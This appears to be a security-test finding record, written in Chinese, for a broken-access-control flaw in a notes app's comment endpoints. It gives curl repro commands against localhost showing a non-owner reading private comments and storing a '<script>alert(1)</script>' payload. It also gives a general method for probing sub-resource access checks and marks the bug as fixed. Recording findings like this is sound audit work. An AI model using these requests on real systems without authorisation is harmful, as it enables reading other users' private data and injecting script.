# VULN-022 评论端点不校验笔记访问权（跨用户读私密评论 + 向任意笔记注入评论）

- type: Broken-Access-Control / IDOR / BOLA / Stored-XSS-delivery
- discovered_round: 9
- severity: high
- endpoint: GET /api/notes/:id/comments ; POST /api/notes/:id/comments
- repro:
  ```bash
  curl -s -X POST http://localhost:3000/api/notes/1/comments -H 'Content-Type: application/json' -H "Authorization: Bearer $VIC" -d '{"body":"victim private comment"}'
  curl -s -o /dev/null -w "%{http_code}\n" http://localhost:3000/api/notes/1 -H "Authorization: Bearer $MAL"          # 403 (note itself blocked)
  curl -s http://localhost:3000/api/notes/1/comments -H "Authorization: Bearer $MAL"                                  # 200 (comments leaked!)
  curl -s -X POST http://localhost:3000/api/notes/1/comments -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"body":"<script>alert(1)</script>"}'  # 201 (inject)
  ```
- evidence: 非所有者 mallory 读到 victim 私密评论（含评论者 userId），并成功注入评论；`<script>` 原样存储回显；不存在 note→404（存在性枚举）。作者不可伪造（userId/id 请求体被忽略，强制为调用者）。
- root_cause_guess: 评论子端点只按 `:id` 取/写数据，未复用 `GET /api/notes/:id` 的「所有者或协作者」访问判定。
- attack_prompt: 资源新增「子资源」端点（comments/replies/attachments/history/reactions/`:id/xxx`）时单独验证子资源是否复用父资源访问控制。测法：A 建私有父资源+子资源，B（无关账号）对同一父 id 打 GET/POST 子资源。父资源 403 而子资源 200 的不一致即命中；读通=泄露、写通=注入（并查正文是否原样存储 → 存储型 XSS 投递）。
- status: fixed-in-round-10 (regression-verified by attacker: non-owner GET/POST comments on others' notes -> 403)
